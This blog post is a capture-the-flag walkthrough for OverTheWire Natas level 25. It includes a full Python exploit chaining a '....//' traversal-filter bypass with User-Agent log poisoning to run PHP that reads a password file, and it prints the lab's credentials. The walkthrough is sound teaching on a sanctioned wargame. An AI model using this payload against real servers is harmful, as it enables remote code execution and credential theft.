---
title: "OverTheWire Natas — Level 24 → 25"
description: "A step by step tutorial for OverTheWire Natas Level 24 → 25 — Python-only exploit!"
pubDate: "2024-04-27"
slug: "overTheWire-Natas-Level-24-to-25"
category: "Web"
series: "natas"
seriesOrder: 25
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "lfi-rfi", "http"]
officialUrl: "https://overthewire.org/wargames/natas/natas25.html"
comments: true
readingTime: 1
---

## Login

URL: [http://natas25.natas.labs.overthewire.org](http://natas25.natas.labs.overthewire.org)  

Credentials: **natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws**

```bash
# Quick check:
curl -u natas25:ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws 
  http://natas25.natas.labs.overthewire.org/
````

![homepage](/assets/images/natas/level-24-to-25/homepage.jpg)

---

## Task

Exploit two weaknesses together:

1. **Weak directory traversal filter** (`str_replace("../","",...)`)
2. **Log poisoning** via the `User-Agent` string

Goal: include our own poisoned log and execute arbitrary PHP to dump the next password.

---

## A little bit of Theory

Relevant source code:

```php
if (strstr($filename,"../")) {
    $filename = str_replace("../","",$filename);
}
...
$log = $log . " " . $_SERVER['HTTP_USER_AGENT'];
$fd = fopen("/var/www/natas/natas25/logs/natas25_" . session_id() . ".log","a");
fwrite($fd,$log);
```

* The traversal check is **naive**: `....//` bypasses it.
* Logs are written under `logs/natas25_<PHPSESSID>.log`.
* Our **User-Agent** is appended to the log → we can inject PHP.

---

## Full Python Exploit

Steps:

1. Start a session → get `PHPSESSID`.
2. **Poison the log**: request with `User-Agent=<?php ... ?>` *and* a traversal param to force `logRequest()`.
3. Include the log file using `lang=....//logs/natas25_<PHPSESSID>.log`.
4. Our PHP executes and prints the password between `PW:...:PW`.

```python
#!/usr/bin/env python3
import re, requests

BASE = "http://natas25.natas.labs.overthewire.org/"
AUTH = ("natas25", "ckELKUWZUfpOv6uxS6M7lXBpBssJZ4Ws")

PAYLOAD = '<?php echo "PW:".file_get_contents("/etc/natas_webpass/natas26").":PW"; ?>'
MARKER = re.compile(r"PW:([A-Za-z0-9]{32}):PW")

with requests.Session() as s:
    s.auth = AUTH

    # Get PHPSESSID
    s.get(BASE)
    sid = s.cookies.get("PHPSESSID")
    print(f"[i] PHPSESSID = {sid}")

    # Poison log (must trigger traversal so logRequest() runs)
    s.get(BASE, params={"lang": "....//dummy"}, headers={"User-Agent": PAYLOAD})

    # Try sibling log include
    lang = f"....//logs/natas25_{sid}.log"
    r = s.get(BASE, params={"lang": lang})

    m = MARKER.search(r.text)
    if not m:
        # Fallback: absolute path with traversal hops
        hop = "....//" * 8
        lang = hop + f"var/www/natas/natas25/logs/natas25_{sid}.log"
        r = s.get(BASE, params={"lang": lang})
        m = MARKER.search(r.text)

    if not m:
        print(r.text[:800])
        raise SystemExit("[-] Password marker not found.")

    print(f"[+] natas26 password = {m.group(1)}")
```

Run:

```bash
python3 natas25_exploit.py
```

Example output:

```
[i] PHPSESSID = e1ci2h8fgj31acafb8ojeamj9f
[+] natas26 password = cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE
```

---

## Password

```
cVXXwxMS3Y26n5UZU89QgpGmWCelaQlE
```

---

## Troubleshooting

* **Still no PW?**

  * Make sure the poison step used both **User-Agent** and `lang=....//dummy`.
* **Markers don’t show up?**

  * Increase hop count (`....//` \* 12).
  * Verify the `sid` matches your current PHPSESSID cookie.
* **Payload echoed literally (not executed)?**

  * You’re not including the log; check `lang` points at `logs/natas25_<sid>.log`.

---

**Boom 🎉** Pure Python `requests` exploit — no Burp needed. On to **natas26**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)

